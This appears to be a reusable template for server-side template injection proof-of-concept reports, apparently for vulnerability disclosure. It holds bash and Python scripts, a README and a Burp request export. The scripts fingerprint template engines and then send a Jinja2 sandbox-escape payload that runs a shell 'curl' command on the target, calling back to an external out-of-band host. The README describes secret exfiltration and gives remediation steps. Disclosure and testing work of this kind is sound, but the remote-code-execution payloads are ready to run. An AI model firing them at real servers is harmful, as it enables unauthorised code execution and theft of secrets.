---
type: ssti
---

# SSTI PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
OOB_SESSION="{OOB_SESSION}"   # interactsh session for blind/RCE confirmation
CANARY="{CANARY}"

send() {
  local payload="$1"
  curl -sS -X {METHOD} "${TARGET}{ENDPOINT}" \
    -H "Content-Type: application/json" \
    --data "$(jq -nc --arg t "$payload" '{template:$t}')"
  echo ""
}

echo "=== Step 1: Baseline (literal text) ==="
send "Hello World"

echo "=== Step 2: Engine fingerprint via arithmetic ==="
echo "--- jinja2 / twig: {{7*7}} ---"
send "{{7*7}}"
echo "--- freemarker: \${7*7} ---"
send "\${7*7}"
echo "--- erb: <%= 7*7 %> ---"
send "<%= 7*7 %>"
echo "--- velocity: #set+\$x ---"
send "#set(\$x=7*7)\$x"

echo "=== Step 3: Cross-check with different operands (8*8=64, 13*13=169) ==="
send "{{8*8}}"
send "{{13*13}}"

echo "=== Step 4: OOB probe (Jinja2 sandbox escape variant) ==="
send "{{config.__class__.__init__.__globals__['os'].popen('curl https://${OOB_SESSION}/${CANARY}').read()}}"

echo ""
echo "Oracle: any of"
echo "  - response body contains '49' AND not '7*7' (and same for 64/169 cross-check)"
echo "  - interactsh callback within 60s containing '${CANARY}'"
echo "  - timing delta >= 4500ms across 3 runs of {{ ''.__class__... sleep 5 ... }}"
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

SSTI on {ENDPOINT}.
Identifies the template engine via arithmetic fingerprinting, then escalates
to OOB / RCE for confirmation.
"""
import re
import statistics
import sys
import time

import requests

TARGET = "https://{TARGET_HOST}"
ENDPOINT = "{ENDPOINT}"
METHOD = "{METHOD}"
OOB_SESSION = "{OOB_SESSION}"
CANARY = "{CANARY}"

ARITHMETIC_PROBES = [
    ("jinja2_twig", "{{7*7}}", "49"),
    ("jinja2_twig", "{{8*8}}", "64"),
    ("jinja2_twig", "{{13*13}}", "169"),
    ("freemarker", "${7*7}", "49"),
    ("erb", "<%= 7*7 %>", "49"),
    ("velocity", "#set($x=7*7)$x", "49"),
]

JINJA_OOB = (
    "{{config.__class__.__init__.__globals__['os']"
    f".popen('curl https://{OOB_SESSION}/{CANARY}').read()}}}}"
)
JINJA_SLEEP = (
    "{{''.__class__.__mro__[1].__subclasses__()"
    "|map(attribute='__name__')|list}}"  # safe enumeration to confirm subclass index
)


def render(template: str) -> requests.Response:
    return requests.request(
        METHOD, f"{TARGET}{ENDPOINT}",
        json={"template": template}, timeout=30,
    )


def main() -> int:
    base = render("Hello World").text
    print(f"[baseline] {base[:80]}...")

    detected = []
    for engine, payload, expected in ARITHMETIC_PROBES:
        body = render(payload).text
        # rendered AND not literal AND not present in baseline
        hit = expected in body and payload not in body and expected not in base
        marker = "VULN" if hit else "ok"
        print(f"[{marker}] engine={engine:<14} payload={payload!r:<30} "
              f"expected={expected!r}  body~{body[:60]!r}")
        if hit:
            detected.append(engine)

    if not detected:
        print("\n[NOT_VULNERABLE] no arithmetic evaluation across engines")
        return 1

    print(f"\n[+] Likely engine(s): {set(detected)}")
    print(f"[+] Sending Jinja2-style OOB probe (canary {CANARY}) ...")
    render(JINJA_OOB)
    print(f"    poll Interactsh: interactsh-client -session {OOB_SESSION}")

    print("[VULNERABLE] SSTI confirmed via arithmetic; verify OOB to upgrade to RCE.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: Server-Side Template Injection
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}` (parameter: `template`)
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The `template` field at `{ENDPOINT}` is passed unsanitized into a
server-side template engine (Jinja2 / Twig / FreeMarker / Velocity / ERB).
An attacker can inject template syntax to evaluate arithmetic
expressions, access engine internals, and ultimately execute arbitrary
code on the host.

## Reproduction

### Prerequisites
- `python3 + requests`, `curl`, `jq`
- Fresh Interactsh session for OOB confirmation; substitute
  `{OOB_SESSION}` and `{CANARY}`.

### Steps

1. Run `python3 poc.py`.
2. The arithmetic fingerprint identifies the engine (e.g. Jinja2: `{{7*7}}`
   renders to `49`, but the literal `7*7` does not appear in the output).
3. The cross-check operands `8*8=64`, `13*13=169` rule out hardcoded `49`.
4. The OOB probe (Jinja2 sandbox escape) triggers an Interactsh callback
   within 60s if the engine permits the escape.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **RCE** via engine internals: Jinja2 sandbox escape, FreeMarker
  `freemarker.template.utility.Execute`, Velocity `Runtime.getRuntime()`.
- **Configuration / secret exfiltration** through the template's variable
  context (`{{config.SECRET_KEY}}`, `{{settings}}`).
- **SSRF / file read** as RCE precursors.

## Suggested Fix

1. **Do not let users author templates.** Use a logic-less templating
   layer (Mustache, Handlebars without helpers) when user input must
   participate in rendering — and even then, only as **data**, not as
   the template body.
2. If user templates are unavoidable, run them in a hardened sandbox:
   - Jinja2: `SandboxedEnvironment` and disable `__class__`/`__mro__`
     attribute access.
   - Twig: `SandboxExtension` with explicit allowlist.
   - FreeMarker: enforce `Configuration#setNewBuiltinClassResolver`.
3. Run the renderer in a separate process with seccomp/AppArmor to limit
   blast radius if escape succeeds.
4. Audit the template engine's CVE feed; engines change defaults often.
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Content-Type: application/json

{"template": "{{7*7}}"}
]]></request>
    <comment>SSTI — Jinja2/Twig arithmetic fingerprint; expect '49' in body</comment>
  </item>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Content-Type: application/json

{"template": "{{config.__class__.__init__.__globals__['os'].popen('curl https://{OOB_SESSION}/{CANARY}').read()}}"}
]]></request>
    <comment>SSTI — Jinja2 sandbox escape OOB; expect Interactsh callback</comment>
  </item>
</items>
```
